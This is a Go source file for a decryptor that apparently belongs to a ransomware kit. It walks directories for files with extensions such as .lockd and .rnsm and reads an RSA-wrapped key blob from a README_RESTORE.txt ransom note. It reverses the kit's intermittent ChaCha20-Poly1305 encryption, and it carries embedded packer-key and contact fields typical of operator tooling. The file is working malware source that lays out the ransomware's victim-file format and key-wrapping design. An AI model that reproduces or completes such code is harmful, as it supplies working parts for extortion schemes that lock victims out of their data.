package main

import (
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/pem"
	"flag"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"unsafe"

	"golang.org/x/crypto/argon2"
	"golang.org/x/crypto/chacha20poly1305"
)

var (
	embeddedPackerKey string
	embeddedContact   string
)

const (
	dSaltSize   = 16
	dNonceSize  = chacha20poly1305.NonceSizeX
	dTagSize    = chacha20poly1305.Overhead
	dHeaderSize = dSaltSize + dNonceSize + 8 + 4 + 1 + 3

	dFlagPartial = 1 << 0

	dPartialThreshold = 16 << 20
	dPartialMin       = 4 << 20
	dPartialMax       = 64 << 20
	dPartialRatio     = 4

	dChunkSizeMin = 256 << 10
	dChunkSizeMax = 16 << 20

	blobVersion = 1
)

var dEncryptedExts = []string{".xyzx", ".encr", ".lockd", ".cryptx", ".rnsm"}

// ======================= memory helpers =======================

func memclr(b []byte) {
	for i := range b {
		b[i] = 0
	}
	runtime.KeepAlive(b)
}

func lockMemory(b []byte) func() {
	if len(b) == 0 {
		return func() {}
	}
	ptr := unsafe.Pointer(&b[0])
	size := uintptr(len(b))
	if err := mlock(ptr, size); err != nil {
		return func() {
			memclr(b)
		}
	}
	return func() {
		_ = munlock(ptr, size)
		memclr(b)
	}
}

// ======================= formato =======================

func computeEncLen(size int64) (int64, bool) {
	if size <= dPartialThreshold {
		return size, false
	}
	n := size / dPartialRatio
	if n < dPartialMin {
		n = dPartialMin
	}
	if n > dPartialMax {
		n = dPartialMax
	}
	if n > size {
		n = size
	}
	return n, true
}

func setNonce(dst, base []byte, idx uint64) {
	copy(dst, base)
	binary.LittleEndian.PutUint64(dst[dNonceSize-8:], idx)
}

func makeAAD(idx uint64, origSize int64, cs uint32, flags byte) []byte {
	aad := make([]byte, 22)
	binary.LittleEndian.PutUint64(aad[0:8], idx)
	binary.LittleEndian.PutUint64(aad[8:16], uint64(origSize))
	binary.LittleEndian.PutUint32(aad[16:20], cs)
	aad[20] = flags
	aad[21] = 0
	return aad
}

func deriveKey(packerKey, salt []byte) []byte {
	return argon2.IDKey(packerKey, salt, 3, 64*1024, 4, 32)
}

func originalPathOf(p string) string {
	for _, e := range dEncryptedExts {
		if strings.HasSuffix(strings.ToLower(p), e) {
			return strings.TrimSuffix(p, e)
		}
	}
	return p + ".decrypted"
}

// ======================= RSA privada =======================

func parseRSAPrivateKey(pemBytes []byte) (*rsa.PrivateKey, error) {
	block, _ := pem.Decode(pemBytes)
	if block == nil {
		return nil, fmt.Errorf("failed to decode private key PEM")
	}
	if k, err := x509.ParsePKCS1PrivateKey(block.Bytes); err == nil {
		return k, nil
	}
	k, err := x509.ParsePKCS8PrivateKey(block.Bytes)
	if err != nil {
		return nil, fmt.Errorf("failed to parse private key: %w", err)
	}
	rsaKey, ok := k.(*rsa.PrivateKey)
	if !ok {
		return nil, fmt.Errorf("private key is not RSA")
	}
	return rsaKey, nil
}

// decryptRSABlob decifra o blob do README_RESTORE.txt.
// Formato do plaintext: [version 1B][fileID 16B][hostnameLen 2B][hostname NB][timestamp 8B][packerKey NB]
func decryptRSABlob(priv *rsa.PrivateKey, blobB64 string) ([]byte, string, string, int64, error) {
	ct, err := base64.StdEncoding.DecodeString(blobB64)
	if err != nil {
		return nil, "", "", 0, fmt.Errorf("base64 decode: %w", err)
	}
	pt, err := rsa.DecryptOAEP(sha256.New(), nil, priv, ct, nil)
	if err != nil {
		return nil, "", "", 0, fmt.Errorf("RSA decrypt: %w", err)
	}
	defer memclr(pt)

	if len(pt) < 1+16+2+8+1 {
		return nil, "", "", 0, fmt.Errorf("blob too short")
	}
	if pt[0] != blobVersion {
		return nil, "", "", 0, fmt.Errorf("unsupported blob version: %d", pt[0])
	}
	fileID := hex.EncodeToString(pt[1:17])
	hl := binary.BigEndian.Uint16(pt[17:19])
	if len(pt) < 19+int(hl)+8+1 {
		return nil, "", "", 0, fmt.Errorf("blob truncated")
	}
	hostname := string(pt[19 : 19+int(hl)])
	ts := int64(binary.BigEndian.Uint64(pt[19+int(hl) : 19+int(hl)+8]))
	packerKey := pt[19+int(hl)+8:]

	return packerKey, fileID, hostname, ts, nil
}

func extractRSABlobFromReadme(readmePath string) (string, string, error) {
	data, err := os.ReadFile(readmePath)
	if err != nil {
		return "", "", err
	}
	var fileID, blob string
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, "FILE-ID:") {
			fileID = strings.TrimSpace(strings.TrimPrefix(line, "FILE-ID:"))
		} else if strings.HasPrefix(line, "RSA-BLOB:") {
			blob = strings.TrimSpace(strings.TrimPrefix(line, "RSA-BLOB:"))
		}
	}
	if blob == "" {
		return fileID, "", fmt.Errorf("RSA-BLOB not found in %s", readmePath)
	}
	return fileID, blob, nil
}

// ======================= decifragem =======================

func decryptFile(encPath string, packerKey []byte) error {
	in, err := os.Open(encPath)
	if err != nil {
		return err
	}
	defer in.Close()

	info, err := in.Stat()
	if err != nil {
		return err
	}
	if info.Size() < int64(dHeaderSize) {
		return fmt.Errorf("file too small")
	}

	hdr := make([]byte, dHeaderSize)
	if _, err := io.ReadFull(in, hdr); err != nil {
		return err
	}
	salt := hdr[:dSaltSize]
	baseNonce := hdr[dSaltSize : dSaltSize+dNonceSize]
	origSize := int64(binary.LittleEndian.Uint64(hdr[dSaltSize+dNonceSize:]))
	cs := binary.LittleEndian.Uint32(hdr[dSaltSize+dNonceSize+8:])
	flags := hdr[dSaltSize+dNonceSize+12]

	if cs < dChunkSizeMin || cs > dChunkSizeMax {
		return fmt.Errorf("invalid chunkSize in header: %d", cs)
	}
	chunkSize := int64(cs)
	partial := flags&dFlagPartial != 0

	key := deriveKey(packerKey, salt)
	unlock := lockMemory(key)
	defer unlock()

	aead, err := chacha20poly1305.NewX(key)
	if err != nil {
		return err
	}

	encLen, partialCalc := computeEncLen(origSize)
	if partial != partialCalc {
		return fmt.Errorf("partial flag mismatch: header=%v calc=%v", partial, partialCalc)
	}

	nChunks := (encLen + chunkSize - 1) / chunkSize
	outPath := originalPathOf(encPath)
	out, err := os.OpenFile(outPath, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, 0644)
	if err != nil {
		return err
	}

	pos := int64(dHeaderSize)
	buf := make([]byte, chunkSize+dTagSize)
	for i := int64(0); i < nChunks; i++ {
		want := chunkSize
		if (i+1)*chunkSize > encLen {
			want = encLen - i*chunkSize
		}
		if _, err := in.ReadAt(buf[:want+dTagSize], pos); err != nil && err != io.EOF {
			out.Close()
			os.Remove(outPath)
			return err
		}
		nonce := make([]byte, dNonceSize)
		setNonce(nonce, baseNonce, uint64(i))
		pt, err := aead.Open(nil, nonce, buf[:want+dTagSize], makeAAD(uint64(i), origSize, cs, flags))
		if err != nil {
			out.Close()
			os.Remove(outPath)
			return fmt.Errorf("auth failed chunk %d: %v", i, err)
		}
		if _, err := out.WriteAt(pt, i*chunkSize); err != nil {
			out.Close()
			os.Remove(outPath)
			return err
		}
		pos += want + dTagSize
	}

	if partial {
		remaining := origSize - encLen
		if _, err := in.Seek(pos, io.SeekStart); err != nil {
			out.Close()
			os.Remove(outPath)
			return err
		}
		if _, err := out.Seek(encLen, io.SeekStart); err != nil {
			out.Close()
			os.Remove(outPath)
			return err
		}
		for remaining > 0 {
			n := chunkSize
			if n > remaining {
				n = remaining
			}
			if _, err := io.ReadFull(in, buf[:n]); err != nil && err != io.EOF {
				out.Close()
				os.Remove(outPath)
				return err
			}
			if _, err := out.Write(buf[:n]); err != nil {
				out.Close()
				os.Remove(outPath)
				return err
			}
			remaining -= n
		}
	}

	if err := out.Sync(); err != nil {
		out.Close()
		return err
	}
	if err := out.Close(); err != nil {
		return err
	}
	return os.Remove(encPath)
}

func processFile(path string, packerKey []byte) {
	if err := decryptFile(path, packerKey); err != nil {
		fmt.Printf("FAIL %s: %v\n", path, err)
	} else {
		fmt.Printf("OK   %s\n", path)
	}
}

// ======================= key acquisition =======================

func readKeyFromStdin() []byte {
	stat, err := os.Stdin.Stat()
	if err != nil {
		return nil
	}
	if (stat.Mode() & os.ModeCharDevice) != 0 {
		return nil
	}
	raw := make([]byte, 128)
	unlockRaw := lockMemory(raw)
	defer unlockRaw()
	n, _ := os.Stdin.Read(raw)
	if n == 0 {
		return nil
	}
	line := strings.TrimSpace(string(raw[:n]))
	b, err := hex.DecodeString(line)
	if err != nil || len(b) < 16 {
		return nil
	}
	return b
}

func resolveKeyFromArgsOrStdin() []byte {
	if b := readKeyFromStdin(); b != nil {
		return b
	}
	if embeddedPackerKey != "" {
		if b, err := hex.DecodeString(embeddedPackerKey); err == nil && len(b) >= 16 {
			return b
		}
	}
	for _, a := range os.Args[1:] {
		if b, err := hex.DecodeString(a); err == nil && len(b) >= 16 {
			fmt.Fprintln(os.Stderr, "[warn] packer key via argv — visible in process list")
			return b
		}
	}
	return nil
}

// ======================= main =======================

func main() {
	var (
		rsaBlobArg = flag.String("rsa-blob", "", "base64 RSA blob from README_RESTORE.txt")
		privateKey = flag.String("private-key", "", "path to RSA private key PEM")
		readmePath = flag.String("readme", "", "path to README_RESTORE.txt (auto-extracts FILE-ID and RSA-BLOB)")
	)
	flag.Parse()
	args := flag.Args()

	var packerKey []byte

	if *readmePath != "" {
		if *privateKey == "" {
			fmt.Println("--readme requires --private-key")
			os.Exit(1)
		}
		fileID, blob, err := extractRSABlobFromReadme(*readmePath)
		if err != nil {
			fmt.Println("readme:", err)
			os.Exit(1)
		}
		*rsaBlobArg = blob
		fmt.Printf("FILE-ID from readme: %s\n", fileID)
	}

	if *rsaBlobArg != "" && *privateKey != "" {
		privPEM, err := os.ReadFile(*privateKey)
		if err != nil {
			fmt.Println("read private key:", err)
			os.Exit(1)
		}
		priv, err := parseRSAPrivateKey(privPEM)
		memclr(privPEM)
		if err != nil {
			fmt.Println("parse private key:", err)
			os.Exit(1)
		}
		pk, fileID, hostname, ts, err := decryptRSABlob(priv, *rsaBlobArg)
		if err != nil {
			fmt.Println("decrypt blob:", err)
			os.Exit(1)
		}
		fmt.Printf("FILE-ID:   %s\n", fileID)
		fmt.Printf("Hostname:  %s\n", hostname)
		fmt.Printf("Timestamp: %d\n", ts)
		packerKey = pk
	} else {
		packerKey = resolveKeyFromArgsOrStdin()
	}

	if packerKey == nil {
		fmt.Println("Usage:")
		fmt.Println("  echo <packer-key-hex> | ./decryptor <file-or-dir>")
		fmt.Println("  ./decryptor --rsa-blob <b64> --private-key <pem> <file-or-dir>")
		fmt.Println("  ./decryptor --readme <README_RESTORE.txt> --private-key <pem> <file-or-dir>")
		os.Exit(1)
	}
	unlockKey := lockMemory(packerKey)
	defer unlockKey()

	target := ""
	for _, a := range args {
		if _, err := os.Stat(a); err == nil {
			target = a
			break
		}
	}
	if target == "" {
		for _, a := range os.Args[1:] {
			if _, err := os.Stat(a); err == nil {
				target = a
				break
			}
		}
	}
	if target == "" {
		fmt.Println("No valid target found")
		os.Exit(1)
	}

	info, err := os.Stat(target)
	if err != nil {
		fmt.Println("Invalid target:", err)
		os.Exit(1)
	}

	if info.IsDir() {
		filepath.WalkDir(target, func(p string, d os.DirEntry, err error) error {
			if err != nil || d.IsDir() {
				return nil
			}
			lower := strings.ToLower(p)
			for _, e := range dEncryptedExts {
				if strings.HasSuffix(lower, e) {
					processFile(p, packerKey)
					break
				}
			}
			return nil
		})
	} else {
		processFile(target, packerKey)
	}
}
